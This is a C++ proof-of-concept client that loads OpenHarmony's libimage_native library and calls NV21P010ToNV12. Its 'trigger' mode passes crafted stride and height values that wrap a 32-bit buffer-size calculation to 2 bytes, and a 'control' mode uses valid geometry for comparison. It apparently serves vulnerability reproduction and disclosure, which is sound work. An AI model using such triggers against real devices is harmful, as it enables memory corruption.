/* Real-library client for image_framework P010 intermediate-buffer wrap.
 *
 * Case: image_framework_p010_budget_wrap
 * Target: real out/x86_64_virt/multimedia/image_framework/libimage_native.z.so
 * Symbol: OHOS::Media::ImageFormatConvertUtils::NV21P010ToNV12
 *         (exported, @@1.0; mangles to the dlsym name below)
 *
 *   ./client <libimage_native.z.so> control   valid geometry -> returns true
 *   ./client <libimage_native.z.so> trigger   0x80000001 / 0xFFFFFFFE / 3 -> wrapped budget 2 bytes
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

/* Minimal ABI mirror of image_type.h / image_format_convert_utils.h.
 * Layout copied field-for-field from
 * foundation/multimedia/image_framework/interfaces/innerkits/include/image_type.h
 * (Size + YUVDataInfo, YUVConvertColorSpaceDetails, DestConvertInfo). */
namespace OHOS {
namespace Media {

enum class PixelFormat : int32_t { UNKNOWN = 0, NV12 = 9 };
enum class AllocatorType : int32_t { DEFAULT = 0, SHARE_MEM_ALLOC = 2 };
enum class ColorSpace : int32_t { UNKNOWN = 0, SRGB = 2 };
enum class YuvConversion : int32_t { BT601 = 0 };

struct Size {
    int32_t width = 0;
    int32_t height = 0;
};

struct YUVDataInfo {
    Size imageSize;
    uint32_t yWidth = 0;
    uint32_t yHeight = 0;
    uint32_t uvWidth = 0;
    uint32_t uvHeight = 0;
    uint32_t yStride = 0;
    uint32_t uStride = 0;
    uint32_t vStride = 0;
    uint32_t uvStride = 0;
    uint32_t yOffset = 0;
    uint32_t uOffset = 0;
    uint32_t vOffset = 0;
    uint32_t uvOffset = 0;
};

struct YUVConvertColorSpaceDetails {
    uint8_t srcRange = 0;
    uint8_t dstRange = 0;
    YuvConversion srcYuvConversion = YuvConversion::BT601;
    YuvConversion dstYuvConversion = YuvConversion::BT601;
};

struct DestConvertInfo {
    uint32_t width = 0;
    uint32_t height = 0;
    PixelFormat format = PixelFormat::UNKNOWN;
    AllocatorType allocType = AllocatorType::SHARE_MEM_ALLOC;
    uint8_t *buffer = nullptr;
    uint32_t bufferSize = 0;
    uint32_t yStride = 0;
    uint32_t uvStride = 0;
    uint32_t yOffset = 0;
    uint32_t uvOffset = 0;
    void *context = nullptr;
    YUVConvertColorSpaceDetails yuvConvertCSDetails;
};

}  // namespace Media
}  // namespace OHOS

using namespace OHOS::Media;

using ConvertFn = bool (*)(const uint8_t *, const YUVDataInfo &, DestConvertInfo &, ColorSpace);

static const char *kSym =
    "_ZN4OHOS5Media23ImageFormatConvertUtils14NV21P010ToNV12EPKhRKNS0_11YUVDataInfoERNS0_15DestConvertInfoENS0_10ColorSpaceE";

int main(int argc, char **argv)
{
    const char *libPath = (argc > 1) ? argv[1]
        : "/home/beichen/oh/out/x86_64_virt/multimedia/image_framework/libimage_native.z.so";
    const bool control = (argc > 2 && strcmp(argv[2], "control") == 0);

    void *handle = dlopen(libPath, RTLD_NOW | RTLD_LOCAL);
    if (handle == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto fn = reinterpret_cast<ConvertFn>(dlsym(handle, kSym));
    if (fn == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    alignas(16) uint8_t src[64];
    alignas(16) uint8_t dst[64];
    (void)memset(src, 0x11, sizeof(src));
    (void)memset(dst, 0, sizeof(dst));

    YUVDataInfo info;
    info.yWidth = 2;
    info.yHeight = 2;
    info.yStride = 2;
    info.uvWidth = 1;
    if (control) {
        info.uvStride = 2;
        info.uvHeight = 1;
        info.uvOffset = 4;
    } else {
        info.uvStride = 0x80000001u;
        info.uvHeight = 0xFFFFFFFEu;
        info.uvOffset = 3;
    }

    DestConvertInfo dest;
    dest.width = 2;
    dest.height = 2;
    dest.format = PixelFormat::NV12;
    dest.allocType = AllocatorType::SHARE_MEM_ALLOC;
    dest.buffer = dst;
    dest.bufferSize = sizeof(dst);

    uint32_t wrapped = (info.uvOffset + info.uvStride * info.uvHeight) * 2u;
    fprintf(stderr,
        "[run] %s real libimage_native NV21P010ToNV12 uvStride=0x%08X uvHeight=0x%08X uvOffset=%u -> budget=%u\n",
        control ? "control" : "trigger", info.uvStride, info.uvHeight, info.uvOffset, wrapped);
    fflush(stderr);

    bool ok = fn(src, info, dest, ColorSpace::SRGB);
    fprintf(stderr, "[run] NV21P010ToNV12 returned %s\n", ok ? "true" : "false");
    fflush(stderr);
    return ok ? 0 : 1;
}
